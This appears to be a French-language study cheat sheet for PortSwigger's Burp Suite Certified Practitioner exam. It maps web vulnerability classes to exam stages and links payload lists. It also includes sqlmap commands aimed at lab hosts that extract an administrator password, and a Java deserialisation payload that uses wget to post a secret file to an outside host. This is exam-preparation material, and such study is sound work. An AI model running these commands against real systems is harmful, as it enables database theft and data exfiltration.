---
icon: bug
---

# BSCP guide

### BSCP Certification - Cheat Sheet

{% hint style="danger" %}
La **BSCP (Burp Suite Certified Practitioner)** est une certification de **PortSwigger** qui valide des compétences avancées en **tests d’intrusion d’applications web**.\
Elle évalue la capacité à identifier et exploiter des vulnérabilités réelles en utilisant **Burp Suite** dans un environnement pratique.\
Cette certification est reconnue dans le domaine de la **cybersécurité** comme preuve d’expertise technique en sécurité offensive.
{% endhint %}

<table data-full-width="false"><thead><tr><th data-type="content-ref"></th><th data-type="checkbox">Stage 1: Get Access to Any User</th><th data-type="checkbox">Stage 2: Privilege Escalation</th><th data-type="checkbox">Stage 3: File System Access Goal</th></tr></thead><tbody><tr><td><a href="injection-sql/">injection-sql</a></td><td>false</td><td>true</td><td>true</td></tr><tr><td><a href="xss/">xss</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="csrf/">csrf</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="clickjacking/">clickjacking</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="dom/">dom</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="cors/">cors</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="xxe/">xxe</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="ssrf/">ssrf</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="smuggling-de-requetes/">smuggling-de-requetes</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="injection-de-commandes/">injection-de-commandes</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="ssti/">ssti</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="traversee-de-repertoires/">traversee-de-repertoires</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="controle-dacces/">controle-dacces</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="authentication/">authentication</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="websockets/">websockets</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="empoisonnement-du-cache/">empoisonnement-du-cache</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="deserialisation/">deserialisation</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="information-disclosure/">information-disclosure</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="logique-metier/">logique-metier</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="en-tete-host/">en-tete-host</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="oauth-authentication/">oauth-authentication</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="televersement-de-fichiers/">televersement-de-fichiers</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="jwt/">jwt</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="competences-essentielles/">competences-essentielles</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="pollution-de-prototype/">pollution-de-prototype</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="graphql/">graphql</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="race-conditions/">race-conditions</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="injection-nosql/">injection-nosql</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="tests-dapi/">tests-dapi</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="attaques-llm-web/">attaques-llm-web</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="desillusion-du-cache/">desillusion-du-cache</a></td><td>false</td><td>false</td><td>false</td></tr></tbody></table>

#### Burp Suite — Scan (rappels)

* **Scan du domaine complet**
* Repérer / tester les **points d’injection** directement dans **Repeater**

***

#### SSRF — repère rapide

* Cible locale : `localhost:6566`

#### Ressources / listes utiles

* **Cheatsheets XSS**

{% embed url="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

* **usernames**

{% embed url="https://portswigger.net/web-security/authentication/auth-lab-usernames" %}

* **passwords**

{% embed url="https://portswigger.net/web-security/authentication/auth-lab-passwords" %}

* **wordlists**

{% embed url="https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study/tree/main/wordlists" %}

* **payloads**

{% embed url="https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study/blob/main/payloads/README.md" %}

* **sqli**

{% embed url="https://portswigger.net/web-security/sql-injection/cheat-sheet" %}

* **sqlmap**

<details>

<summary>Payload scan</summary>

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>sqlmap -u "https://&#x3C;TARGET_HOST>/filtered_search?find=&#x26;organize=5&#x26;order=ASC&#x26;BlogArtist=" \
</strong>  -p order \
  --level=5 \
  --risk=3 \
  --batch \
  --threads=10 \
  --cookie="session=&#x3C;SESSION_COOKIE_VALUE>; _lab=&#x3C;LAB_COOKIE_VALUE>"
</code></pre>

* -dbms=db\_type --force-dbms

</details>

<details>

<summary>Example scan</summary>

{% code overflow="wrap" %}
```bash
sqlmap -u "https://0a1400b40315d2b281a58fd100800004.web-security-academy.net/filtered_search?find=&organize=5&order=ASC&BlogArtist=" \
  -p order \
  --level=5 \
  --risk=3 \
  --batch \
  --threads=10 \
  --sql-query="SELECT password FROM users WHERE username='administrator'" \
  --dbms=PostgreSQL --force-dbms
  --cookie="session=wQNQm4WZ02ejWneR9Pk9jLFj0CyhL6ZK; _lab=46%7cMCwCFFlBvtBGUO72q7EOE9BRElfWPqyZAhQU6FcgzznQodiX5Tl8CsBk3Z%2bI9k1Wq1bc8fahR4IhUOCdfA1mZQupxKDL9hIHaaFhDD0pHN7AryzO0yL91mmU7MQwQB36UQhzJXMmld2gz%2byaV%2fPoyNwaSVS5yLQREbtaTXV15Kv05MM%3d"
```
{% endcode %}

\--columns -T users -D public

\--dump -T users -C username,password

</details>

* **methodology**

{% embed url="https://github.com/TheGetch/Burp-Suite-Certified-Practitioner-Prep/blob/main/Methodology.md" %}

* **java désérialisation (java 8)**

```bash
CommonsCollections6 '/usr/bin/wget --post-file /home/carlos/secret https://...'
```

#### Hypothèses de comportement (labs)

* Chaque application n’a **au maximum qu’un seul utilisateur actif**, connecté soit en **user**, soit en **admin**.
* Cet utilisateur **revient sur la page d’accueil toutes les 15 secondes**.
* Il **clique sur tous les liens** présents dans les e-mails envoyés par l’application.
* Le serveur d’exploitation et sa fonction **“send to victim”** peuvent servir à viser des failles **réfléchies (reflected)**.

<figure><img src="../.gitbook/assets/image (69).png" alt=""><figcaption></figcaption></figure>
